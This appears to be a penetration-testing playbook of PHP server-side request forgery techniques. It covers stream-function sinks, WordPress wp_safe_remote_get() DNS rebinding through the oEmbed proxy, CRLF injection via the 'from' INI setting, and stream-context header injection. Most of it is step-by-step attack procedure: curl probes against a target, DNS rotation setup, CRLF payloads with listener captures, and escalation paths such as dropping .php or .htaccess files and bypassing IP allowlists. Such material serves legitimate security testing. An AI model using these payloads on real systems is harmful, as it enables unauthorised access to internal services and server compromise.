## URL-aware PHP functions as SSRF sinks

**When to use:** The application fetches a URL you supply (avatar-by-URL, webhook, "import from URL", thumbnail/PDF render) and the fetch is done by a PHP stream function rather than cURL.

**Preconditions:** `allow_url_fopen=On` (default in most builds) for the `http://` wrapper. `file://`, `php://` and `data://` availability depends on `allow_url_include` and the target function — `file://` works even with `allow_url_fopen=Off`.

1. Identify which sink performs the fetch; the sink decides what you can observe back.

| Sink | Body returned? | Use |
|---|---|---|
| `file_get_contents($url)` | yes, whole body | Read + exfiltrate internal content |
| `fopen($url, "r")` | handle only | Read + send elsewhere |
| `file($url)` | yes, array of lines | Line-oriented leak |
| `readfile($url)` | yes, streamed to output | Direct passthrough |
| `md5_file($url)` | no, hash only | Blind oracle / content confirmation |
| `copy($url, $local)` | no, writes to disk | Arbitrary file write (drop a `.php`, `.user.ini`, `.htaccess`) |
| `getimagesize($url)` | metadata only | Blind confirmation without body leak |

2. Probe each candidate URL through the application's parameter, not through the PHP CLI, and watch for the wrapper's own error strings (`failed to open stream`, `Unable to find the wrapper "http"`), which name the sink.

```bash
# Baseline probes through the application
curl -sS -o /dev/null -w "%{http_code} %{size_download} %{time_total}\n" \
  --data-urlencode 'url=http://127.0.0.1:8081/' 'https://TARGET/fetch'
```

3. Use a content-length/hash differential as a blind oracle when only `md5_file()` or `getimagesize()` are reachable.

```bash
# Local reference behaviour of each sink against a listener
php -r 'var_dump(@file_get_contents("http://127.0.0.1:8081/"));'
php -r 'var_dump(@md5_file("http://127.0.0.1:8081/"));'
php -r 'var_dump(@getimagesize("http://127.0.0.1:8081/"));'
```

4. If `copy()` is reachable, treat the SSRF as a file-write primitive first and only then as a read primitive.

---

## WordPress `wp_safe_remote_get()` DNS rebinding

**When to use:** The target is WordPress and a parameter reaches the WordPress HTTP API (`wp_safe_remote_get()` and its wrappers). The safe helpers call `wp_http_validate_url()` **before** the request, so a hostname that resolves to an allowed address during validation can resolve to a different address during the fetch.

**Preconditions:**

- WordPress core version unpatched in the range the research covered — confirm the exact core version and the bundled HTTP-library version before attempting; a patched core resolves and connects to the same IP.
- The HTTP transport resolves the hostname separately from the validation step (cURL transport re-resolves at connect time).
- You control a DNS zone with a short TTL and can alternate answers between an allowed address and `127.0.0.1`.
- Access to the vulnerable parameter (REST `url` detail controller, oEmbed discovery, plugin "import from URL", updater-style fetch).

1. Confirm WordPress and transport versions.

```bash
curl -sS https://TARGET/ | grep -iE 'generator|wp-content'
curl -sS https://TARGET/wp-includes/version.php | head -20
```

2. Enumerate the affected callers and pick the one you can reach.

| Caller / wrapper | Reachability |
|---|---|
| `wp_safe_remote_request()` | core HTTP API, used by plugins and core features |
| `wp_safe_remote_post()` | same, POST variant |
| `wp_safe_remote_head()` | same, HEAD variant |
| `WP_REST_URL_Details_Controller::get_remote_url()` | `POST /wp-json/oembed/1.0/proxy` |
| `download_url()` | plugin/theme install and update flows |
| `wp_remote_fopen()` | wrapper around the HTTP API |
| `WP_oEmbed::discover()` | oEmbed discovery on pasted links |

3. Set up alternating DNS answers and confirm the rotation before pointing WordPress at it.

```bash
# A record must alternate between the allowed IP and loopback; TTL 0
dig +short A rebind.example.com
for i in 1 2 3 4; do dig +short A rebind.example.com; sleep 1; done
```

4. Submit the hostname (not the IP) to the reachable caller and retry — success depends on the race between the validation resolution and the request resolution.

```bash
curl -sS -X POST 'https://TARGET/wp-json/oembed/1.0/proxy' \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://rebind.example.com:8081/"}'
```

5. Confirm the server-side fetch landed on loopback by pointing the alternating answer at your listener.

---

## CRLF header injection through the `from` INI setting

**When to use:** The PHP HTTP stream wrapper is the fetch mechanism and the runtime still honours the `from` directive without stripping CR/LF. Test only against an isolated target — the injected headers are sent to the destination.

**Preconditions:**

- PHP version where the HTTP wrapper's `from` handling still accepts CR/LF (the behaviour was fixed after being reported upstream) — verify the target's PHP version first; on a patched runtime the directive is sanitised and nothing is injected.
- The `from` directive must be settable at runtime (`ini_set('from', ...)` not blocked by `disable_functions` or ini hardening).
- The request must go through the HTTP stream wrapper, not cURL (cURL does not use `from`).

1. Set the directive, then trigger a fetch to a listener you control.

```php
// The following creates a From header and injects an additional header.
ini_set("from", "Hi\r\nInjected: I HAVE IT");
file_get_contents("http://127.0.0.1:8081");
```

2. Capture the raw request on the listener and confirm the split.

```bash
# Raw listener, no HTTP parsing
nc -l -p 8081
```

```
GET / HTTP/1.1
From: Hi
Injected: I HAVE IT
Host: 127.0.0.1:8081
Connection: close
```

3. If the split appears, the same primitive lets you append `Cookie:`, `Authorization:` or `X-Forwarded-For:` lines to any wrapper-based request — useful against internal services that trust a header.
4. Negative result: no injected header and a clean single `From:` value means the runtime is patched; do not report it.

---

## Stream context header injection

**When to use:** The application copies untrusted input into the `header` option of an HTTP stream context. This is not a PHP bug — it is an application flaw, so it reproduces on fully patched runtimes.

**Preconditions:** A stream context is built from request data, i.e. `stream_context_create()` with a `http`/`https` `header` string derived from user input.

1. Locate the sink in source or in a leaked file.

```bash
grep -rEn "stream_context_create|['\"]header['\"]\s*=>" --include=*.php .
```

2. Deliver a CRLF-bearing value in the field the app copies into the header string.

```php
$url = "https://example.com/";
$options = [
'http' => [
'method' => 'GET',
'header' => "Accept-Language: en\r\n" .
"Cookie: foo=bar\r\n" .
"User-Agent: SecurityTestClient/1.0\r\n",
],
];

$context = stream_context_create($options);
$file = file_get_contents($url, false, $context);
```

3. Verify on a listener that the extra headers arrive as separate lines.

```bash
nc -l -p 8081
```

4. Escalate: with header injection you can satisfy internal services that require `Cookie`, `Authorization`, `X-Forwarded-For` or a specific `Host` — a plain SSRF that cannot reach them otherwise.

| Primitive | What it unlocks |
|---|---|
| Header injection only | Authenticated internal GET/POST, IP allowlist bypass via `X-Forwarded-For` |
| Header injection + `from` bug | Same, on older runtimes where `from` is injectable |
| Header injection + redirect follow | Two-stage: allowed host redirects to internal service with injected headers |
